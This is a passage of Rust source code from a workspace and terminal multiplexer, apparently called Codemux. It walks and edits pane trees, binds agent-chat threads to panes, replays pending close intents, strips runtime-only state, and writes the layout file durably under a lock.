/// distinguishes "not found" from "found but unbound").
fn agent_chat_thread_for_pane(
    root: &PaneNodeSnapshot,
    target_pane_id: &str,
) -> Option<Option<String>> {
    match root {
        PaneNodeSnapshot::AgentChat {
            pane_id,
            thread_id,
            ..
        } if pane_id.0 == target_pane_id => Some(thread_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| agent_chat_thread_for_pane(child, target_pane_id)),
        _ => None,
    }
}

/// Locate an `AgentChat` leaf with an active session and return its
/// `(provider, thread_id)` pair. `None` when the pane id does not match,
/// is not an agent-chat leaf, or has not yet been bound to a thread —
/// callers (workspace/tab/pane close) treat that as nothing to tear down.
pub(crate) fn agent_chat_thread_pair_for_pane(
    root: &PaneNodeSnapshot,
    target_pane_id: &str,
) -> Option<(crate::agent_provider::ProviderKind, String)> {
    match root {
        PaneNodeSnapshot::AgentChat {
            pane_id,
            thread_id: Some(thread),
            provider: Some(kind),
            ..
        } if pane_id.0 == target_pane_id => Some((*kind, thread.clone())),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| agent_chat_thread_pair_for_pane(child, target_pane_id)),
        _ => None,
    }
}

/// Assign (or clear) the `thread_id` on an `AgentChat` leaf.
fn assign_agent_chat_thread(
    root: &mut PaneNodeSnapshot,
    target_pane_id: &str,
    new_thread_id: &Option<String>,
) -> bool {
    match root {
        PaneNodeSnapshot::AgentChat {
            pane_id,
            thread_id,
            ..
        } if pane_id.0 == target_pane_id => {
            *thread_id = new_thread_id.clone();
            true
        }
        PaneNodeSnapshot::Split { children, .. } => children
            .iter_mut()
            .any(|child| assign_agent_chat_thread(child, target_pane_id, new_thread_id)),
        _ => false,
    }
}

/// A successful [`AppStateStore::claim_agent_chat_pane`], carrying the
/// binding the claim replaced so the caller can roll back or stop the
/// session that used to own the pane.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AgentChatPaneClaim {
    pub previous: (Option<crate::agent_provider::ProviderKind>, Option<String>),
    /// Whether the claim actually rewrote the binding. `false` means the
    /// pane was already on exactly this `(provider, thread_id)` — a restart
    /// of the session that owns it — so there is no new binding to publish
    /// and the caller can skip its `app-state` emit.
    pub changed: bool,
}

/// Why a [`AppStateStore::claim_agent_chat_pane`] was refused.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PaneClaimConflict {
    /// Read-only provenance or reserved namespace; the pane stays untouched.
    ReadOnly(String),
    /// No `AgentChat` pane with this id exists (closed, or never created).
    PaneNotFound { pane_id: String },
    /// Another thread already owns the pane. Carries the binding in force
    /// so the caller can tell the losing client what won.
    PaneAlreadyBound {
        pane_id: String,
        thread_id: String,
        provider: Option<crate::agent_provider::ProviderKind>,
    },
}

/// Mutable access to an `AgentChat` leaf's `(provider, thread_id)` pair, so
/// both halves of the binding are always read and written under one borrow.
/// Splitting them lets a provider handoff persist a new thread while leaving
/// the pane on its previous adapter, which misroutes the resume on restart.
fn agent_chat_binding_mut<'a>(
    root: &'a mut PaneNodeSnapshot,
    target_pane_id: &str,
) -> Option<(
    &'a mut Option<crate::agent_provider::ProviderKind>,
    &'a mut Option<String>,
)> {
    match root {
        PaneNodeSnapshot::AgentChat {
            pane_id,
            provider,
            thread_id,
            ..
        } if pane_id.0 == target_pane_id => Some((provider, thread_id)),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter_mut()
            .find_map(|child| agent_chat_binding_mut(child, target_pane_id)),
        _ => None,
    }
}

fn pane_exists_in_node(node: &PaneNodeSnapshot, pane_id: &str) -> bool {
    match node {
        PaneNodeSnapshot::Terminal { pane_id: pid, .. }
        | PaneNodeSnapshot::Browser { pane_id: pid, .. }
        | PaneNodeSnapshot::AgentChat { pane_id: pid, .. } => pid.0 == pane_id,
        PaneNodeSnapshot::Split { children, .. } => {
            children.iter().any(|c| pane_exists_in_node(c, pane_id))
        }
    }
}

/// Remove workspaces whose serialized kind no longer exists, together with
/// their terminal sessions. This keeps layouts written by older releases safe
/// to load without retaining the retired feature implementation.
pub fn strip_removed_workspaces_from_snapshot(
    mut snapshot: AppStateSnapshot,
) -> AppStateSnapshot {
    let removed_session_ids: std::collections::HashSet<String> = snapshot
        .workspaces
        .iter()
        .filter(|w| w.workspace_type == WorkspaceType::Removed)
        .flat_map(|w| collect_terminal_sessions(&w.surfaces))
        .collect();

    let removed_workspace_ids: std::collections::HashSet<String> = snapshot
        .workspaces
        .iter()
        .filter(|w| w.workspace_type == WorkspaceType::Removed)
        .map(|w| w.workspace_id.0.clone())
        .collect();

    snapshot
        .terminal_sessions
        .retain(|s| !removed_session_ids.contains(s.session_id.0.as_str()));
    snapshot
        .workspaces
        .retain(|w| w.workspace_type != WorkspaceType::Removed);

    if removed_workspace_ids.contains(&snapshot.active_workspace_id.0) {
        snapshot.active_workspace_id = snapshot
            .workspaces
            .first()
            .map(|w| w.workspace_id.clone())
            .unwrap_or_else(|| WorkspaceId(String::new()));
    }

    snapshot
}

impl LayoutCloseIntent {
    fn needs_replay(&self, snapshot: &AppStateSnapshot) -> bool {
        match self {
            Self::Pane(id) => find_pane_location(&snapshot.workspaces, id).is_some(),
            Self::Session { workspace_id, session_id } => {
                terminal_pane_for_close_intent(snapshot, workspace_id, session_id).is_some()
            }
            Self::Tab { workspace_id, tab_id } => snapshot.workspaces.iter().any(|workspace| {
                workspace.workspace_id.0 == *workspace_id && workspace.tabs.iter().any(|tab| tab.tab_id == *tab_id)
            }),
            Self::Workspace(id) => snapshot.workspaces.iter().any(|workspace| workspace.workspace_id.0 == *id),
            Self::ConsumedArchive { workspace_id, archive_id } =>
                snapshot.workspaces.iter().any(|ws| ws.workspace_id.0 == *workspace_id)
                    || snapshot.archived_workspaces.iter().any(|entry| entry.archive_id == *archive_id),
            Self::Archive(archive) => {
                self.closed_workspace_id().is_some_and(|id| snapshot.workspaces.iter().any(|ws| ws.workspace_id.0 == id))
                    || archive.change_for(snapshot).is_some()
            }
        }
    }
}

enum ArchiveChange { Install, Remove }

impl PendingArchive {
    pub(crate) fn replacement_in(&self, snapshot: &AppStateSnapshot) -> bool {
        self.restored_workspace_id.as_ref().is_some_and(|id|
            snapshot.workspaces.iter().any(|workspace| &workspace.workspace_id.0 == id))
    }

    fn change_for(&self, snapshot: &AppStateSnapshot) -> Option<ArchiveChange> {
        if self.replacement_in(snapshot) {
            snapshot.archived_workspaces.iter().any(|e| e.archive_id == self.entry.archive_id)
                .then_some(ArchiveChange::Remove)
        } else {
            (!archive_installed_or_superseded(snapshot, &self.entry)).then_some(ArchiveChange::Install)
        }
    }
}

fn archive_installed_or_superseded(snapshot: &AppStateSnapshot, entry: &ArchivedWorkspaceSnapshot) -> bool {
    snapshot.archived_workspaces.iter().any(|other| other.supersedes_or_matches(entry))
}

impl ArchivedWorkspaceSnapshot {
    pub(crate) fn supersedes_or_matches(&self, entry: &Self) -> bool {
        // Archives have second-resolution timestamps. New archive UUIDs order
        // same-second entries; older archives used the numeric workspace counter.
        let order = |archive: &ArchivedWorkspaceSnapshot| {
            let archive_uuid = uuid::Uuid::parse_str(&archive.archive_id).ok()
                .filter(|id| id.get_version_num() == 7);
            let legacy_counter = archive.workspace_id.rsplit_once('-')
                .and_then(|(_, suffix)| suffix.parse::<u64>().ok());
            (archive.archived_at, archive_uuid, legacy_counter)
        };
        self.archive_id == entry.archive_id
            || (!is_chat_child_entry(entry) && !is_chat_child_entry(self)
                && self.cwd == entry.cwd && self.worktree_path == entry.worktree_path
                && order(self) > order(entry))
    }
}

fn terminal_pane_for_close_intent(
    snapshot: &AppStateSnapshot,
    workspace_id: &str,
    session_id: &str,
) -> Option<PaneId> {
    snapshot.workspaces.iter()
        .find(|workspace| workspace.workspace_id.0 == workspace_id)?
        .surfaces.iter()
        .find_map(|surface| find_terminal_pane_id(&surface.root, session_id))
}

#[cfg(unix)]
fn workspace_is_local(snapshot: &AppStateSnapshot, workspace_id: &str) -> bool {
    snapshot.workspaces.iter().any(|workspace| {
        workspace.workspace_id.0 == workspace_id && workspace.host_id.is_none()
    })
}

/// Install activated successors before replaying closes that may refer to the
/// new IDs. Translate an older session-scoped close in memory and keep its
/// original key for journal retirement.
#[cfg(unix)]
pub(crate) fn restore_terminal_replacements_and_layout_closes(
    store: &AppStateStore,
    replacements: &[crate::database::daemon_closes::PendingTerminalReplacement],
    closes: &[LayoutCloseIntent],
) -> Result<(), String> {
    if replacements.is_empty() {
        return restore_pending_layout_closes(store, closes);
    }
    let mut closes = closes.to_vec();
    for replacement in replacements {
        let successor = replacement.replacement_session_id();
        store.replace_terminal_session(
            &replacement.workspace_id,
            &replacement.old_session_id,
            &successor,
            || true,
        )?;
        if workspace_is_local(&store.inner.lock().unwrap(), &replacement.workspace_id) {
            for close in &mut closes {
                if let LayoutCloseIntent::Session { workspace_id, session_id } = close {
                    if *workspace_id == replacement.workspace_id && *session_id == replacement.old_session_id {
                        session_id.clone_from(&successor);
                    }
                }
            }
        }
    }
    restore_pending_layout_closes(store, &closes)
}

/// A close intent can outlive the last saved layout. Apply it before any
/// terminal hydration can reattach to the old shell or launch a replacement.
pub(crate) fn restore_pending_layout_closes(
    store: &AppStateStore,
    closes: &[LayoutCloseIntent],
) -> Result<(), String> {
    for close in closes {
        if !close.needs_replay(&store.inner.lock().unwrap()) {
            continue;
        }
        match close {
            LayoutCloseIntent::Pane(id) => { store.close_pane_with_selection(id, false)?; }
            LayoutCloseIntent::Session { workspace_id, session_id } => {
                let pane = terminal_pane_for_close_intent(&store.inner.lock().unwrap(), workspace_id, session_id);
                if let Some(pane) = pane {
                    store.close_pane_with_selection(&pane.0, false)?;
                }
            }
            LayoutCloseIntent::Tab { workspace_id, tab_id } => { store.close_tab(workspace_id, tab_id)?; }
            LayoutCloseIntent::Workspace(id) => { store.close_workspace(id)?; }
            LayoutCloseIntent::ConsumedArchive { workspace_id, archive_id } => {
                if store.find_workspace(workspace_id).is_some() {
                    store.close_workspace(workspace_id)?;
                }
                if store.find_archived_workspace(archive_id).is_some() {
                    store.remove_archived_workspace(archive_id)?;
                }
            }
            LayoutCloseIntent::Archive(archive) => {
                if let Some(id) = close.closed_workspace_id() {
                    if store.find_workspace(id).is_some() {
                        store.close_workspace(id)?;
                    }
                }
                let change = archive.change_for(&store.inner.lock().unwrap());
                match change {
                    Some(ArchiveChange::Install) => store.add_archived_workspace(archive.entry.clone()),
                    Some(ArchiveChange::Remove) => { store.remove_archived_workspace(&archive.entry.archive_id)?; }
                    None => {}
                }
            }
        }
    }
    Ok(())
}

fn default_app_state() -> AppStateSnapshot {
    let workspace_id = WorkspaceId(next_id("workspace"));
    let surface_id = SurfaceId(next_id("surface"));
    let pane_id = PaneId(next_id("pane"));
    let session_id = SessionId(next_id("session"));
    let default_tab_id = next_id("tab");
    let cwd = current_project_root().display().to_string();
    let shell = env::var("SHELL").ok();

    AppStateSnapshot {
        schema_version: APP_STATE_SCHEMA_VERSION,
        // Unstamped: the default state is a pre-emit baseline. Every emitted
        // snapshot goes through `stamped_snapshot`, which fills both fields.
        snapshot_revision: 0,
        snapshot_instance: String::new(),
        archived_workspaces: Vec::new(),
        active_workspace_id: workspace_id.clone(),
        workspaces: vec![WorkspaceSnapshot {
            workspace_id,
            is_git: true,
            title: "Workspace 1".into(),
            workspace_type: WorkspaceType::Standard,
            cwd: cwd.clone(),
            git_branch: None,
            git_ahead: 0,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
            worktree_path: None,
            project_root: None,
            project_uid: None,
            workspace_kind: None,
            protected: false,
            divergent_copy: false,
            pr_number: None,
            pr_state: None,
            pr_url: None,
            pr_head_branch: None,
            prs: Vec::new(),
            base_branch: None,
            provider_kind: None,
            linked_issue: None,
            notifications_muted: false,
            pinned_at: None,
            notification_count: 0,
            latest_agent_state: Some("idle".into()),
            tabs: vec![TabSnapshot {
                tab_id: default_tab_id.clone(),
                kind: TabKind::Terminal,
                title: "Terminal".into(),
                surface_id: Some(surface_id.clone()),
                browser_id: None,
                icon: None,
            }],
            active_tab_id: default_tab_id,
            active_surface_id: surface_id.clone(),
            surfaces: vec![SurfaceSnapshot {
                surface_id,
                title: "Main Surface".into(),
                active_pane_id: pane_id.clone(),
                root: PaneNodeSnapshot::Terminal {
                    pane_id,
                    session_id: session_id.clone(),
                    title: "Terminal".into(),
                },
            }],
            host_id: None,
            remote_cwd: None,
            remote_root: None,
            attach_only: false,
            imported_snapshot_only: Some(false),
            last_active_at: Some(current_time_ms_signed()),
            last_visited_at: Some(current_time_ms_signed()),
            parent_workspace_id: None,
        }],
        terminal_sessions: vec![TerminalSessionSnapshot {
            session_id,
            daemon_unused: true,
            restore_predecessor_session_id: None,
            title: "Terminal 1".into(),
            shell,
            cwd,
            cols: 80,
            rows: 24,
            state: TerminalSessionState::Starting,
            last_message: Some("Preparing shell session".into()),
            exit_code: None,
            original_command: None,
            adapter_captures: Default::default(),
        }],
        browser_sessions: vec![],
        agent_browser_sessions: vec![],
        notifications: vec![],
        detected_ports: vec![],
        pane_statuses: HashMap::new(),
        manual_monitors: HashMap::new(),
        persistence: PersistenceSchema {
            schema_version: PERSISTENCE_SCHEMA_VERSION,
            stores_layout_metadata: true,
            stores_terminal_metadata: true,
            stores_live_process_state: false,
        },
        config: CodemuxConfigSnapshot {
            config_version: CODEMUX_CONFIG_VERSION,
            default_shell: env::var("SHELL").ok(),
            theme_source: "omarchy_or_default".into(),
            linux_first: true,
            notification_sound_enabled: true,
            ai_commit_message_enabled: true,
            ai_commit_message_cli: None,
            ai_commit_message_model: None,
            ai_resolver_enabled: false,
            ai_resolver_cli: None,
            ai_resolver_model: None,
            ai_resolver_strategy: default_resolver_strategy(),
        },
    }
}

pub fn session_id_for_pane(root: &PaneNodeSnapshot, target_pane_id: &PaneId) -> Option<SessionId> {
    match root {
        PaneNodeSnapshot::Terminal {
            pane_id,
            session_id,
            ..
        } if pane_id == target_pane_id => Some(session_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| session_id_for_pane(child, target_pane_id)),
        _ => None,
    }
}

fn browser_id_for_pane(root: &PaneNodeSnapshot, target_pane_id: &PaneId) -> Option<BrowserId> {
    match root {
        PaneNodeSnapshot::Browser {
            pane_id,
            browser_id,
            ..
        } if pane_id == target_pane_id => Some(browser_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| browser_id_for_pane(child, target_pane_id)),
        _ => None,
    }
}

fn pane_tree_contains_session(root: &PaneNodeSnapshot, target_session_id: &str) -> bool {
    match root {
        PaneNodeSnapshot::Terminal { session_id, .. } => session_id.0 == target_session_id,
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .any(|child| pane_tree_contains_session(child, target_session_id)),
        PaneNodeSnapshot::Browser { .. } | PaneNodeSnapshot::AgentChat { .. } => false,
    }
}

fn remove_terminal_from_tree(
    root: &PaneNodeSnapshot,
    target_session_id: &str,
) -> Option<PaneNodeSnapshot> {
    match root {
        PaneNodeSnapshot::Terminal { session_id, .. } if session_id.0 == target_session_id => None,
        PaneNodeSnapshot::Terminal { .. }
        | PaneNodeSnapshot::Browser { .. }
        | PaneNodeSnapshot::AgentChat { .. } => Some(root.clone()),
        PaneNodeSnapshot::Split {
            pane_id,
            direction,
            child_sizes,
            children,
        } => {
            let mut remaining_children: Vec<PaneNodeSnapshot> = Vec::new();
            let mut kept: Vec<usize> = Vec::new();
            for (i, child) in children.iter().enumerate() {
                if let Some(new_child) = remove_terminal_from_tree(child, target_session_id) {
                    remaining_children.push(new_child);
                    kept.push(i);
                }
            }

            match remaining_children.len() {
                0 => None,
                1 => remaining_children.into_iter().next(),
                _ => Some(PaneNodeSnapshot::Split {
                    pane_id: pane_id.clone(),
                    direction: direction.clone(),
                    child_sizes: retained_sizes(child_sizes, &kept),
                    children: remaining_children,
                }),
            }
        }
    }
}

fn first_terminal_pane(root: &PaneNodeSnapshot) -> Option<(PaneId, SessionId)> {
    match root {
        PaneNodeSnapshot::Terminal {
            pane_id,
            session_id,
            ..
        } => Some((pane_id.clone(), session_id.clone())),
        PaneNodeSnapshot::Split { children, .. } => children.iter().find_map(first_terminal_pane),
        PaneNodeSnapshot::Browser { .. } | PaneNodeSnapshot::AgentChat { .. } => None,
    }
}

fn collect_pane_ids_from_node(node: &PaneNodeSnapshot) -> Vec<String> {
    match node {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => vec![pane_id.0.clone()],
        PaneNodeSnapshot::Split { children, .. } => {
            children.iter().flat_map(collect_pane_ids_from_node).collect()
        }
    }
}

/// The pane an agent notification is about, plus the workspace facts that
/// decide whether to raise it and where clicking it should go.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NotificationTarget {
    pub workspace_id: String,
    pub workspace_title: String,
    pub pane_id: String,
    pub muted: bool,
    pub in_active_workspace: bool,
}

pub fn find_terminal_pane_id(root: &PaneNodeSnapshot, target_session_id: &str) -> Option<PaneId> {
    match root {
        PaneNodeSnapshot::Terminal {
            pane_id,
            session_id,
            ..
        } if session_id.0 == target_session_id => Some(pane_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| find_terminal_pane_id(child, target_session_id)),
        _ => None,
    }
}

#[cfg(unix)]
fn terminal_session_binding_mut<'a>(
    root: &'a mut PaneNodeSnapshot,
    target_session_id: &str,
) -> Option<&'a mut SessionId> {
    match root {
        PaneNodeSnapshot::Terminal { session_id, .. } if session_id.0 == target_session_id => Some(session_id),
        PaneNodeSnapshot::Split { children, .. } => children.iter_mut()
            .find_map(|child| terminal_session_binding_mut(child, target_session_id)),
        _ => None,
    }
}

/// Resolve a chat `thread_id` to the `AgentChat` pane bound to it, if any.
/// The chat-pane counterpart to [`find_terminal_pane_id`]: the terminal
/// walker matches on the PTY `session_id` and skips `AgentChat` nodes, so
/// chat status publishing needs this thread-keyed resolver instead. Only
/// panes that have already been bound to a session (`thread_id.is_some()`)
/// can match.
pub fn find_agent_chat_pane_id(root: &PaneNodeSnapshot, target_thread_id: &str) -> Option<PaneId> {
    match root {
        PaneNodeSnapshot::AgentChat {
            pane_id,
            thread_id: Some(thread_id),
            ..
        } if thread_id == target_thread_id => Some(pane_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| find_agent_chat_pane_id(child, target_thread_id)),
        _ => None,
    }
}

pub fn collect_terminal_sessions(surfaces: &[SurfaceSnapshot]) -> Vec<String> {
    surfaces
        .iter()
        .flat_map(|surface| collect_terminal_sessions_from_node(&surface.root))
        .collect()
}

/// Walk every surface in a workspace and pull out `(provider, thread_id)`
/// pairs for `AgentChat` panes that have an active session bound. Used by
/// the workspace/tab close paths to feed `provider.stop_session` so the
/// JSON-RPC sidecar process and its background tokio tasks tear down
/// instead of leaking — the tasks keep `Arc<Session>` alive in a refcycle
/// with the session's `JoinHandle` vec, so `Drop` never fires unless
/// `stop_session` aborts them via the shutdown channel.
pub fn collect_agent_chat_threads(
    surfaces: &[SurfaceSnapshot],
) -> Vec<(crate::agent_provider::ProviderKind, String)> {
    let mut out = Vec::new();
    for surface in surfaces {
        collect_agent_chat_threads_from_tree(&surface.root, &mut out);
    }
    out
}

fn collect_terminal_sessions_from_node(root: &PaneNodeSnapshot) -> Vec<String> {
    match root {
        PaneNodeSnapshot::Terminal { session_id, .. } => vec![session_id.0.clone()],
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .flat_map(collect_terminal_sessions_from_node)
            .collect(),
        PaneNodeSnapshot::Browser { .. } | PaneNodeSnapshot::AgentChat { .. } => vec![],
    }
}

fn rebalance_sizes(existing: &[f32], target_len: usize) -> Vec<f32> {
    if target_len == 0 {
        return vec![];
    }

    if existing.len() == target_len {
        return normalize_sizes(existing.to_vec());
    }

    normalize_sizes(vec![1.0 / target_len as f32; target_len])
}

/// Sizes for the children that survived a removal, renormalized so their
/// relative proportions are preserved. `kept` holds the original indices of
/// the surviving children. Unlike resetting to equal weights, closing one
/// pane in a custom-sized split leaves the remaining panes' ratios intact
/// (e.g. closing the third child of a `[0.5, 0.3, 0.2]` split yields
/// `[0.625, 0.375]`, not `[0.5, 0.5]`).
fn retained_sizes(child_sizes: &[f32], kept: &[usize]) -> Vec<f32> {
    let fallback = if child_sizes.is_empty() {
        0.0
    } else {
        1.0 / child_sizes.len() as f32
    };
    let sizes: Vec<f32> = kept
        .iter()
        .map(|&i| child_sizes.get(i).copied().unwrap_or(fallback))
        .collect();
    normalize_sizes(sizes)
}

fn normalize_sizes(mut sizes: Vec<f32>) -> Vec<f32> {
    if sizes.is_empty() {
        return sizes;
    }

    let min_size = 0.1f32;
    for size in &mut sizes {
        *size = size.max(min_size);
    }

    let total: f32 = sizes.iter().sum();
    if total <= f32::EPSILON {
        return vec![1.0 / sizes.len() as f32; sizes.len()];
    }

    sizes.into_iter().map(|size| size / total).collect()
}

/// Re-run the test at `path` (e.g. `commands::workspace::tests::name`) in a
/// child process whose layout persistence goes to a temporary file. Returns
/// true in the parent, which should return at once; false in the child,
/// which runs the body. Any test that emits app state needs this: an emit
/// persists the layout, by default to the user's own file.
#[cfg(test)]
pub(crate) fn run_with_isolated_layout(path: &str) -> bool {
    if std::env::var_os("CODEMUX_TEST_LAYOUT_PATH").is_some() {
        return false;
    }
    let root = tempfile::tempdir().unwrap();
    let output = std::process::Command::new(std::env::current_exe().unwrap())
        .args(["--exact", path, "--nocapture"])
        .env("CODEMUX_TEST_LAYOUT_PATH", root.path().join("layout.json"))
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(
        output.status.success() && stdout.contains("1 passed"),
        "isolated test {path}: {stdout}\n{}",
        String::from_utf8_lossy(&output.stderr),
    );
    true
}

/// See [`redirect_layout_persistence`].
static LAYOUT_PATH_OVERRIDE: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();

/// For integration tests, which build this library without `cfg(test)`:
/// every layout read and write in this process goes to `path` instead of
/// the user's own file. Call before any app state is emitted; the first
/// call wins. No environment change, so parallel tests stay sound.
#[doc(hidden)]
pub fn redirect_layout_persistence(path: PathBuf) {
    let _ = LAYOUT_PATH_OVERRIDE.set(path);
}

fn persisted_layout_path() -> Option<PathBuf> {
    if let Some(path) = LAYOUT_PATH_OVERRIDE.get() {
        return Some(path.clone());
    }
    // Windows config_dir uses a Known Folder API, not APPDATA overrides.
    // Subprocess-only fixtures must never fall back to the user's layout.
    #[cfg(test)]
    if let Some(path) = std::env::var_os("CODEMUX_TEST_LAYOUT_PATH") {
        return Some(PathBuf::from(path));
    }
    let base = dirs::config_dir()?;
    Some(base.join(crate::APP_DIR_NAME).join("layout.json"))
}

/// Hold ownership of the saved layout from startup through the final write.
/// Socket paths can differ between processes that share this layout.
pub(crate) fn acquire_layout_lock() -> Result<fs::File, String> {
    let layout = persisted_layout_path().ok_or("No config directory for workspace layout")?;
    let parent = layout.parent().ok_or("Workspace layout has no parent directory")?;
    fs::create_dir_all(parent)
        .map_err(|error| format!("Failed to create the layout directory at {}: {error}", parent.display()))?;

    let lock_path = layout.with_extension("lock");
    let mut options = fs::OpenOptions::new();
    options.read(true).write(true).create(true).truncate(false);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    let lock = options.open(&lock_path)
        .map_err(|error| format!("Failed to open the layout lock at {}: {error}", lock_path.display()))?;
    // Keep the lock file in place so contenders always open the same file.
    match lock.try_lock() {
        Ok(()) => Ok(lock),
        Err(fs::TryLockError::WouldBlock) => Err(format!(
            "Codemux is already running with the workspace layout at {}.",
            layout.display(),
        )),
        Err(fs::TryLockError::Error(error)) => Err(format!(
            "Failed to acquire the layout lock at {}: {error}",
            lock_path.display(),
        )),
    }
}

/// Drop the pane statuses that mean nothing after a restart, keeping the ones
/// that do.
///
/// `Working`, `Permission` and `Monitoring` all describe a live process. The
/// agent is dead once the app exits, so restoring a spinner, a permission badge
/// or a watch-loop dot would show the user a state that no process backs — the
/// reason this whole map used to be cleared wholesale. `Monitoring` is the
/// starkest case of the three: a background watch loop that nothing is running
/// is not monitoring, it is a lie the sidebar would tell forever.
///
/// `Review` is a different kind of fact: it means "this agent finished and you
/// have not looked at the result yet", which is just as true after a restart as
/// it was before. Persisting it is what keeps the sidebar's done-checkmark
/// alive across a quit; clearing it made every finished workspace come back
/// looking like the user had already reviewed it.
///
/// Entries whose pane no longer exists are dropped too. Nothing removes a
/// status when its pane goes away (`close_pane` leaves the key behind, and the
/// compatibility/browser strips above delete panes wholesale), so without this the
/// map would grow forever now that it survives restarts.
fn retain_persistable_pane_statuses(snapshot: &mut AppStateSnapshot) {
    let live_panes: std::collections::HashSet<String> = snapshot
        .workspaces
        .iter()
        .flat_map(|workspace| workspace.surfaces.iter())
        .flat_map(|surface| collect_pane_ids_from_node(&surface.root))
        .collect();

    snapshot
        .pane_statuses
        .retain(|pane_id, status| *status == PaneStatus::Review && live_panes.contains(pane_id));
}

/// Strip everything that is runtime-only from a snapshot about to be written to
/// `layout.json`. Separate from [`save_persisted_state`] so the contract can be
/// asserted without a filesystem.
fn persistable_snapshot(snapshot: &AppStateSnapshot) -> AppStateSnapshot {
    // Never persist workspaces whose type has been retired.
    let mut snapshot = strip_removed_workspaces_from_snapshot(snapshot.clone());
    // Browser panes are live streaming connections — stale panes start a
    // daemon with the wrong session name, causing white-screen bugs.
    snapshot = strip_browser_panes_from_snapshot(snapshot);
    // Detected ports are runtime-only state — never persist them.
    snapshot.detected_ports.clear();
    // Same for the manual-monitor flags: they are claims made by live agent
    // processes about work they are still doing, and every one of those
    // processes is gone by the time this file is read again.
    snapshot.manual_monitors.clear();
    // The revision counter is process-lifetime, not persisted state: it restarts
    // at 0 next launch. Persisting a stamped value would seed the restored store
    // with a revision far above the live counter, and every real emit afterwards
    // would look stale to a client that adopted the boot snapshot's number.
    snapshot.snapshot_revision = 0;
    // Same reasoning for the instance token: it names the process that stamped
    // that revision, so once the revision is gone the token would only claim a
    // baseline belongs to a process that no longer exists. Cleared together —
    // an empty token with revision 0 is the "unstamped" pair the renderer
    // ignores, and leaving one of the two behind would make a restored
    // snapshot look like a live one from a dead instance.
    snapshot.snapshot_instance = String::new();
    // Keep only the review checkmarks; working/permission are runtime-only.
    retain_persistable_pane_statuses(&mut snapshot);
    // Agent browser sessions are runtime-only — pane_id/browser_id/user_dismissed
    // become stale after restart and block auto-creation.
    snapshot.agent_browser_sessions.clear();
    snapshot
}

/// Move a fully written and synced `temporary` file over `path`, and make
/// the replacement durable before returning: the directory entry is synced
/// on Unix, and on Windows the move is written through.
fn publish_durably(temporary: tempfile::NamedTempFile, path: &Path) -> Result<(), String> {
    let parent = path.parent().ok_or("No parent directory for a durable replace")?;
    #[cfg(not(windows))]
    temporary
        .persist(path)
        .map_err(|error| format!("Failed to replace layout state: {error}"))?;
    // Commit the directory entry before SQLite may mark the layout complete.
    // After a rename, a sync failure still leaves a whole valid layout, but the
    // caller must keep the recovery journal pending because durability is unknown.
    #[cfg(unix)]
    fs::File::open(parent)
        .and_then(|directory| directory.sync_all())
        .map_err(|error| format!("Failed to sync layout directory: {error}"))?;
    #[cfg(windows)]
    {
        use std::os::windows::ffi::OsStrExt;
        use windows_sys::Win32::Storage::FileSystem::{
            MoveFileExW, SetFileAttributesW, FILE_ATTRIBUTE_NORMAL, MOVEFILE_REPLACE_EXISTING,
            MOVEFILE_WRITE_THROUGH,
        };
        // File bytes were synced through the writable temporary handle above.
        // Windows does not support the Unix read-only-directory flush contract.
        // MoveFileExW WRITE_THROUGH does not return until the move is on disk:
        // https://learn.microsoft.com/windows/win32/api/winbase/nf-winbase-movefileexw
        // Same-directory replacement, without COPY_ALLOWED, never degrades to
        // a cross-volume copy/delete. Durability depends on the filesystem and
        // storage honoring this API, not a claimed universal power-cut guarantee.
        let source = fs::canonicalize(temporary.path())
            .map_err(|error| format!("Failed to resolve layout temporary path: {error}"))?;
        let destination = fs::canonicalize(parent)
            .map_err(|error| format!("Failed to resolve layout directory: {error}"))?
            .join(path.file_name().ok_or("No layout file name")?);
        let source: Vec<u16> = source.as_os_str().encode_wide().chain(Some(0)).collect();
        let destination: Vec<u16> = destination
            .as_os_str()
            .encode_wide()
            .chain(Some(0))
            .collect();
        // Match tempfile::persist's Windows attribute contract: a named temp
        // starts with FILE_ATTRIBUTE_TEMPORARY, unsuitable for durable layout.
        // This does not change its inherited ACL or the Unix permission mode.
        // SAFETY: source is an owned, NUL-terminated UTF-16 path.
        if unsafe { SetFileAttributesW(source.as_ptr(), FILE_ATTRIBUTE_NORMAL) } == 0 {
            return Err(format!(
                "Failed to normalize layout file attributes: {}",
                std::io::Error::last_os_error()
            ));
        }
        temporary
            .as_file()
            .sync_all()
            .map_err(|error| format!("Failed to sync layout file attributes: {error}"))?;
        // into_temp_path closes the file before rename and keeps failure cleanup.
        let _temporary_path = temporary.into_temp_path();
        // SAFETY: both buffers are owned, NUL-terminated UTF-16 paths and stay
        // alive for the call. Flags request immediate same-volume replacement.
        if unsafe {
            MoveFileExW(
                source.as_ptr(),
                destination.as_ptr(),
                MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH,
            )
        } == 0
        {
            return Err(format!(
                "Failed to replace/sync layout state: {}",
                std::io::Error::last_os_error()
            ));
        }
    }
    Ok(())
}

#[cfg(test)]
thread_local! {
    /// Test hook: make the next directory sync on this thread fail.
    static FAIL_DIR_SYNC: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// Commit a directory's entries to disk (Unix).
#[cfg(unix)]
fn sync_dir(dir: &Path) -> std::io::Result<()> {
    #[cfg(test)]
